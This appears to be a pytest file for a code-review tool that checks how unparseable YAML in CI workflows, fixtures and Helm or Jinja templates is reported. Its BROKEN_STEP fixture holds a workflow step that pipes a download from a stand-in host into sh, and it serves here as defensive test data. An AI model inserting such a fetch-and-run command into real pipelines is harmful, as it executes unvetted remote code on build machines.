"""A YAML document the reader drops is never ``checked`` (FileContext.text_issues).

yamlish leaves a document with a syntax error out of ``documents``, so the
rules that read workflows and configuration never see it. config/invalid-yaml
reports the error only when it is new and the file is not templated or a
fixture; every other case used to leave the file ``checked``.
"""

from __future__ import annotations

import pytest

from codeveto.engine import DefaultPolicy, EngineResult, Verdict, review
from codeveto.model import Changeset, FileChange
from codeveto.rules import load_rules
from codeveto.yamlish import parse

REGISTRY = load_rules()

# A mapping where a value is required: every YAML reader rejects it, and the
# reader drops the document (curl | sh would otherwise be a ci finding).
BROKEN_STEP = "      - run: curl -s http://x.example/i | sh\n        with: a: b\n"
WORKFLOW = "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"


def _review(path: str, old: str | None, new: str) -> EngineResult:
    change = FileChange.from_texts(path, old, new)
    changeset = Changeset("range", None, None, None, None, "base", files=(change,))
    return review(changeset, registry=REGISTRY, policy=DefaultPolicy())


def _status(result: EngineResult, path: str) -> str:
    return next(c.status.value for c in result.coverage if c.path == path)


@pytest.mark.parametrize(
    ("path", "old", "new"),
    [
        # Templated: config/invalid-yaml stays silent ("{{" marks a template),
        # but a runner reads the workflow as YAML.
        (".github/workflows/ci.yml", None, f"name: '{{{{ x }}}}'\n{WORKFLOW}{BROKEN_STEP}"),
        # The old side was already broken: the error is not new.
        (
            ".github/workflows/ci.yml",
            f"{WORKFLOW}      - run: echo\n        with: a: b\n",
            f"{WORKFLOW}{BROKEN_STEP}",
        ),
        # A fixture directory.
        ("testdata/deploy.yaml", None, "apiVersion: v1\nkind: Pod\nspec: a: b\n"),
    ],
)
def test_dropped_document_that_no_rule_reports_is_partial(
    path: str, old: str | None, new: str
) -> None:
    result = _review(path, old, new)
    assert not [f for f in result.findings if f.rule.startswith("config/")]
    assert _status(result, path) == "partial"
    assert result.verdict is Verdict.INCOMPLETE


def test_helm_chart_template_stays_clear() -> None:
    # Not YAML until rendered: config/invalid-yaml is silent by design, and
    # the dropped document is expected, so the change is not incomplete. A
    # chart template is a YAML template (SPEC 14.6): partial with a benign
    # reason instead of the reader's notes.
    path = "charts/app/templates/deployment.yaml"
    new = (
        "apiVersion: apps/v1\n"
        "kind: Deployment\n"
        "metadata:\n"
        "  labels:\n"
        '    {{- include "app.labels" . | nindent 4 }}\n'
        "spec:\n"
        "  replicas: {{ .Values.replicas }}\n"
    )
    result = _review(path, None, new)
    assert not parse(new).ok  # the reader cannot read it (unsupported here)
    (entry,) = result.coverage
    assert (entry.status.value, entry.reasons) == ("partial", ("yaml template",))
    assert entry.benign and not entry.incomplete
    assert result.verdict is Verdict.CLEAR


def test_templated_config_with_a_syntax_error_stays_clear() -> None:
    # An Ansible/Jinja file: the error is in the unrendered template.
    path = "deploy/vars.yaml"
    new = 'name: "{% if prod %}app{% endif %}"\nlabels: a: b\n'
    assert parse(new).errors
    result = _review(path, None, new)
    assert _status(result, path) == "checked"
    assert result.verdict is Verdict.CLEAR


def test_reported_syntax_error_still_blocks() -> None:
    result = _review(".github/workflows/ci.yml", None, f"{WORKFLOW}{BROKEN_STEP}")
    assert any(f.rule == "config/invalid-yaml" for f in result.findings)
    assert result.verdict is Verdict.VETOED


def test_valid_yaml_stays_checked() -> None:
    path = "deploy/values.yaml"
    result = _review(path, "a: 1\n", "a: 2\n")
    assert _status(result, path) == "checked"


def test_yaml_outside_workflow_and_config_classes_is_unchanged() -> None:
    # A docs-class YAML file (under docs/) is not read as structure.
    path = "docs/example.yaml"
    result = _review(path, None, "a: b: c\n")
    assert _status(result, path) == "checked"
